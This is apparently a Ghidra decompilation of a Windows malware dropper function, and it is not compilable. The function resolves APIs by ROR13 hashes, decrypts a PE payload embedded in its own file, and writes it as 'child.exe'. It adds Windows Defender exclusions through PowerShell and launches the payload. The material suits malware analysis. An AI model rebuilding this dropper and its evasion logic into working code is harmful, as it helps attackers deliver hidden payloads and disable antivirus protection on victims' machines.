/*
 * pe_stub/dropper.c
 * Ghidra 12.2 pseudo-C (NOT compilable). Module/file names are reconstructed, not original.
 * functions: 1   range: 0x140002b90 - 0x140002b90
 *
 * decrypted strings in this module:
 *   0x140002fc1  "child.exe"
 */

/* ---- drop_and_run_payload @ 0x140002b90 ---- */
ulonglong drop_and_run_payload(longlong param_1,uint param_2,short *param_3)

{
  uint uVar1;
  code *pcVar2;
  uint uVar3;
  int iVar4;
  longlong lVar5;
  code *pcVar6;
  undefined4 extraout_var;
  short *psVar7;
  code *pcVar8;
  longlong lVar9;
  code *pcVar10;
  code *pcVar11;
  char *pcVar12;
  ulonglong uVar13;
  undefined8 uVar14;
  undefined1 *puVar15;
  uint uVar16;
  code *pcVar17;
  uint local_res8 [2];
  uint local_res20 [2];
  undefined8 local_30e0;
  undefined8 uStack_30d8;
  undefined8 local_30d0;
  undefined4 local_30c8;
  undefined8 local_30c4;
  undefined8 uStack_30bc;
  undefined8 local_30b4;
  undefined8 uStack_30ac;
  undefined8 local_30a4;
  undefined8 uStack_309c;
  undefined8 local_3094;
  undefined8 uStack_308c;
  undefined8 local_3084;
  undefined8 uStack_307c;
  undefined8 local_3074;
  undefined8 uStack_306c;
  undefined4 local_3064;
  uint local_3058 [8];
  short local_3038 [2058];
  undefined2 local_2024;
  undefined1 local_1838 [2048];
  ushort local_1038 [1024];
  ushort local_838 [1020];
  undefined8 uStack_40;
  
  uStack_40 = 0x140002bb7;
  pcVar6 = (code *)param_3;
  lVar5 = __chkstk();
  lVar5 = -lVar5;
  if ((*(char *)(param_1 + 0x88) != '\0') && (pcVar6 != (code *)0x0)) {
    uVar1 = *(uint *)(param_1 + 0x84);
    pcVar6 = (code *)(ulonglong)uVar1;
    if (((uVar1 & 2) == 0) && (((uVar1 & 0x10) != 0 && (param_2 != 0)))) {
      *(undefined8 *)((longlong)local_838 + lVar5 + 0x7f8) = 0x140002c02;
      pcVar6 = (code *)footer_get_layout(local_3058,param_1);
      uVar1 = *(uint *)(pcVar6 + 8);
      if (pcVar6[0x10] != (code)0x0) {
        uVar16 = *(uint *)(param_1 + 0x30);
        if ((*(uint *)(param_1 + 0x30) < 0x200) &&
           (uVar16 = *(uint *)pcVar6, 0x1ff < *(uint *)(param_1 + 0x2c))) {
          uVar16 = *(uint *)(param_1 + 0x2c);
        }
        if (param_2 <= uVar16) {
          uVar16 = *(uint *)pcVar6;
        }
        *(undefined8 *)((longlong)local_838 + lVar5 + 0x7f8) = 0x140002c86;
        uVar3 = sub_clamped(uVar16,param_2);
        pcVar17 = (code *)(ulonglong)uVar3;
        pcVar6 = (code *)CONCAT44(extraout_var,uVar3);
        if (uVar3 - 1 < 0x2000000) {
          *(undefined8 *)((longlong)local_838 + lVar5 + 0x7f8) = 0x140002c9e;
          psVar7 = (short *)get_kernel32_base();
          *(undefined8 *)((longlong)local_838 + lVar5 + 0x7f8) = 0x140002cae;
          pcVar8 = (code *)resolve_export_by_ror13(psVar7,0x91afca54);
          *(undefined8 *)((longlong)local_838 + lVar5 + 0x7f8) = 0x140002cbe;
          lVar9 = resolve_export_by_ror13(psVar7,0x7c0017bb);
          *(longlong *)((longlong)local_res20 + lVar5 + 0x10) = lVar9;
          *(undefined8 *)((longlong)local_838 + lVar5 + 0x7f8) = 0x140002cd0;
          lVar9 = resolve_export_by_ror13(psVar7,0xe80a791f);
          *(longlong *)((longlong)local_res20 + lVar5 + 0x18) = lVar9;
          *(undefined8 *)((longlong)local_838 + lVar5 + 0x7f8) = 0x140002ce2;
          pcVar10 = (code *)resolve_export_by_ror13(psVar7,0xffd97fb);
          *(undefined8 *)((longlong)local_838 + lVar5 + 0x7f8) = 0x140002cf6;
          pcVar11 = (code *)resolve_export_by_ror13(psVar7,0x16b3fe88);
          pcVar6 = pcVar11;
          if ((((pcVar8 != (code *)0x0) &&
               (*(longlong *)((longlong)local_res20 + lVar5 + 0x10) != 0)) &&
              (*(longlong *)((longlong)local_res20 + lVar5 + 0x18) != 0)) &&
             ((pcVar10 != (code *)0x0 && (pcVar11 != (code *)0x0)))) {
            *(undefined8 *)((longlong)local_838 + lVar5 + 0x7f8) = 0x140002d41;
            pcVar12 = (char *)(*pcVar8)(0,pcVar17,0x3000,4);
            pcVar6 = (code *)0x0;
            if (pcVar12 != (char *)0x0) {
              *(undefined8 *)((longlong)local_838 + lVar5 + 0x7f8) = 0x140002d52;
              psVar7 = (short *)get_kernel32_base();
              pcVar6 = (code *)0x0;
              if (psVar7 != (short *)0x0) {
                *(undefined8 *)((longlong)local_838 + lVar5 + 0x7f8) = 0x140002d6b;
                lVar9 = resolve_export_by_ror13(psVar7,0x7c0017bb);
                *(longlong *)((longlong)local_res20 + lVar5) = lVar9;
                *(undefined8 *)((longlong)local_838 + lVar5 + 0x7f8) = 0x140002d7d;
                pcVar8 = (code *)resolve_export_by_ror13(psVar7,0x76da08ac);
                *(undefined8 *)((longlong)local_838 + lVar5 + 0x7f8) = 0x140002d91;
                lVar9 = resolve_export_by_ror13(psVar7,0x10fa6516);
                *(longlong *)((longlong)local_res20 + lVar5 + 0x20) = lVar9;
                *(undefined8 *)((longlong)local_838 + lVar5 + 0x7f8) = 0x140002da3;
                lVar9 = resolve_export_by_ror13(psVar7,0xffd97fb);
                *(longlong *)((longlong)local_res20 + lVar5 + 8) = lVar9;
                *(undefined8 *)((longlong)local_838 + lVar5 + 0x7f8) = 0x140002db5;
                pcVar6 = (code *)resolve_export_by_ror13(psVar7,0x45b06d8c);
                if (((*(longlong *)((longlong)local_res20 + lVar5) != 0) && (pcVar8 != (code *)0x0))
                   && ((pcVar2 = *(code **)((longlong)local_res20 + lVar5 + 0x20),
                       pcVar2 != (code *)0x0 &&
                       ((*(longlong *)((longlong)local_res20 + lVar5 + 8) != 0 &&
                        (pcVar6 != (code *)0x0)))))) {
                  *(undefined8 *)((longlong)local_838 + lVar5 + 0x7f8) = 0x140002dfe;
                  pcVar6 = (code *)(*pcVar6)(0,local_1838,0x400);
                  if ((int)pcVar6 != 0) {
                    *(undefined8 *)((longlong)local_838 + lVar5 + 0x830) = 0;
                    *(undefined4 *)((longlong)local_838 + lVar5 + 0x828) = 0x80;
                    *(undefined4 *)((longlong)local_838 + lVar5 + 0x820) = 3;
                    pcVar6 = *(code **)((longlong)local_res20 + lVar5);
                    *(undefined8 *)((longlong)local_838 + lVar5 + 0x7f8) = 0x140002e38;
                    pcVar6 = (code *)(*pcVar6)(local_1838,0x80000000,1,0);
                    if (pcVar6 != (code *)0xffffffffffffffff) {
                      *(undefined8 *)((longlong)local_838 + lVar5 + 0x7f8) = 0x140002e53;
                      (*pcVar8)(pcVar6,uVar16,0,0);
                      local_res8[0] = 0;
                      *(undefined8 *)((longlong)local_838 + lVar5 + 0x820) = 0;
                      *(undefined8 *)((longlong)local_838 + lVar5 + 0x7f8) = 0x140002e72;
                      iVar4 = (*pcVar2)(pcVar6,pcVar12,uVar3,local_res8);
                      pcVar8 = *(code **)((longlong)local_res20 + lVar5 + 8);
                      *(undefined8 *)((longlong)local_838 + lVar5 + 0x7f8) = 0x140002e7b;
                      pcVar6 = (code *)(*pcVar8)(pcVar6);
                      if ((iVar4 != 0) && (local_res8[0] == uVar3)) {
                        if (*(char *)(param_1 + 0x88) == '\0') {
                          pcVar8 = pcVar17;
                        }
                        else {
                          uVar16 = *(uint *)(param_1 + 0x78);
                          pcVar8 = (code *)(ulonglong)uVar3;
                          if ((uVar16 != 0) && ((code *)(ulonglong)uVar16 < pcVar17)) {
                            pcVar8 = pcVar8 + -(longlong)(ulonglong)uVar16;
                          }
                        }
                        if (1 < uVar1) {
                          pcVar8 = (code *)((ulonglong)pcVar8 / (ulonglong)uVar1);
                        }
                        pcVar6 = (code *)0x0;
                        if (pcVar8 != (code *)0x0) {
                          *(longlong *)((longlong)local_838 + lVar5 + 0x820) = param_1;
                          *(undefined8 *)((longlong)local_838 + lVar5 + 0x7f8) = 0x140002ef9;
                          pcVar6 = (code *)payload_destride_and_decrypt(pcVar12,(ulonglong)pcVar17,
                                                         (ulonglong)pcVar8,uVar1,
                                                         *(uint **)((longlong)local_838 +
                                                                   lVar5 + 0x820));
                          if ((((char)pcVar6 != '\0') && (*pcVar12 == 'M')) && (pcVar12[1] == 'Z'))
                          {
                            uVar16 = 0;
                            if (*(char *)(param_1 + 0x88) != '\0') {
                              uVar16 = *(uint *)(param_1 + 0x78);
                            }
                            if ((uVar16 != 0) && ((code *)(ulonglong)uVar16 < pcVar17)) {
                              pcVar17 = pcVar17 + -(longlong)(ulonglong)uVar16;
                            }
                            if (1 < uVar1) {
                              pcVar17 = (code *)((ulonglong)pcVar17 / (ulonglong)uVar1);
                            }
                            *(undefined8 *)((longlong)local_838 + lVar5 + 0x7f8) = 0x140002f73;
                            pcVar8 = (code *)pe_real_size(pcVar12,(ulonglong)pcVar17);
                            pcVar6 = pcVar8;
                            if ((0x3f < *(uint *)(param_1 + 0x2c)) &&
                               (pcVar6 = (code *)(ulonglong)*(uint *)(param_1 + 0x2c),
                               pcVar6 <= pcVar17)) {
                              pcVar8 = pcVar6;
                            }
                            if ((code *)0x3f < pcVar8) {
                              *(undefined8 *)((longlong)local_838 + lVar5 + 0x7f8) = 0x140002fc6;
                              decode_wstring(0x140005330,(ushort *)(local_3038 + 0x800),10);
                              local_2024 = 0;
                              *(undefined8 *)((longlong)local_838 + lVar5 + 0x7f8) = 0x140002fed;
                              pcVar6 = (code *)FUN_1400015c0(local_3038,0x400,param_3,
                                                             local_3038 + 0x800);
                              if ((char)pcVar6 != '\0') {
                                *(undefined8 *)((longlong)local_838 + lVar5 + 0x830) = 0;
                                *(undefined4 *)((longlong)local_838 + lVar5 + 0x828) = 0x80;
                                *(undefined4 *)((longlong)local_838 + lVar5 + 0x820) = 2;
                                pcVar6 = *(code **)((longlong)local_res20 + lVar5 + 0x10);
                                *(undefined8 *)((longlong)local_838 + lVar5 + 0x7f8) = 0x14000301d;
                                pcVar6 = (code *)(*pcVar6)(local_3038,0x40000000,0,0);
                                if (pcVar6 != (code *)0xffffffffffffffff) {
                                  local_res20[0] = 0;
                                  *(undefined8 *)((longlong)local_838 + lVar5 + 0x820) = 0;
                                  pcVar17 = *(code **)((longlong)local_res20 + lVar5 + 0x18);
                                  *(undefined8 *)((longlong)local_838 + lVar5 + 0x7f8) = 0x14000304a
                                  ;
                                  iVar4 = (*pcVar17)(pcVar6,pcVar12,(ulonglong)pcVar8 & 0xffffffff,
                                                     local_res20);
                                  *(undefined8 *)((longlong)local_838 + lVar5 + 0x7f8) = 0x140003055
                                  ;
                                  pcVar6 = (code *)(*pcVar10)(pcVar6);
                                  if ((iVar4 != 0) &&
                                     (pcVar6 = (code *)(ulonglong)local_res20[0], pcVar6 == pcVar8))
                                  {
                                    *(undefined8 *)((longlong)local_838 + lVar5 + 0x7f8) =
                                         0x14000307d;
                                    uVar13 = get_self_path(local_838,0x400);
                                    puVar15 = (undefined1 *)((longlong)local_838 + lVar5 + 0x800);
                                    if ((char)uVar13 != '\0') {
                                      *(undefined8 *)((longlong)local_838 + lVar5 + 0x7f8) =
                                           0x140003092;
                                      uVar13 = build_exclusion_path_2(local_1038,0x400);
                                      puVar15 = (undefined1 *)((longlong)local_838 + lVar5 + 0x800);
                                      if ((char)uVar13 != '\0') {
                                        *(undefined8 *)((longlong)local_838 + lVar5 + 0x7f8) =
                                             0x1400030b0;
                                        defender_add_exclusions_powershell((longlong)local_838,(longlong)param_3,
                                                      (longlong)local_1038,local_3038);
                                        puVar15 = (undefined1 *)
                                                  ((longlong)local_838 + lVar5 + 0x800);
                                      }
                                    }
                                    local_3038[0x400] = 0;
                                    uVar1 = 0;
                                    while (local_3038[0] != 0) {
                                      uVar16 = uVar1 + 1;
                                      if (0x3ff < uVar16) break;
                                      local_3038[(ulonglong)uVar1 + 0x400] = local_3038[uVar1];
                                      uVar1 = uVar16;
                                      local_3038[0] = local_3038[uVar16];
                                    }
                                    local_30c8 = 0x68;
                                    local_3038[(ulonglong)uVar1 + 0x400] = 0;
                                    local_3064 = 0;
                                    local_30d0 = 0;
                                    *(undefined8 **)(puVar15 + 0x48) = &local_30e0;
                                    *(undefined4 **)(puVar15 + 0x40) = &local_30c8;
                                    *(short **)(puVar15 + 0x38) = param_3;
                                    *(undefined8 *)(puVar15 + 0x30) = 0;
                                    *(undefined4 *)(puVar15 + 0x28) = 0;
                                    *(undefined4 *)(puVar15 + 0x20) = 0;
                                    local_30c4 = 0;
                                    uStack_30bc = 0;
                                    local_30b4 = 0;
                                    uStack_30ac = 0;
                                    local_30a4 = 0;
                                    uStack_309c = 0;
                                    local_3094 = 0;
                                    uStack_308c = 0;
                                    local_3084 = 0;
                                    uStack_307c = 0;
                                    local_3074 = 0;
                                    uStack_306c = 0;
                                    local_30e0 = 0;
                                    uStack_30d8 = 0;
                                    *(undefined8 *)(puVar15 + -8) = 0x140003165;
                                    pcVar6 = (code *)(*pcVar11)(local_3038,local_3038 + 0x400,0,0);
                                    if ((int)pcVar6 != 0) {
                                      *(undefined8 *)(puVar15 + -8) = 0x14000316f;
                                      (*pcVar10)(uStack_30d8);
                                      *(undefined8 *)(puVar15 + -8) = 0x140003175;
                                      uVar14 = (*pcVar10)(local_30e0);
                                      return CONCAT71((int7)((ulonglong)uVar14 >> 8),1);
                                    }
                                  }
                                }
                              }
                            }
                          }
                        }
                      }
                    }
                  }
                }
              }
            }
          }
        }
      }
    }
  }
  return (ulonglong)pcVar6 & 0xffffffffffffff00;
}

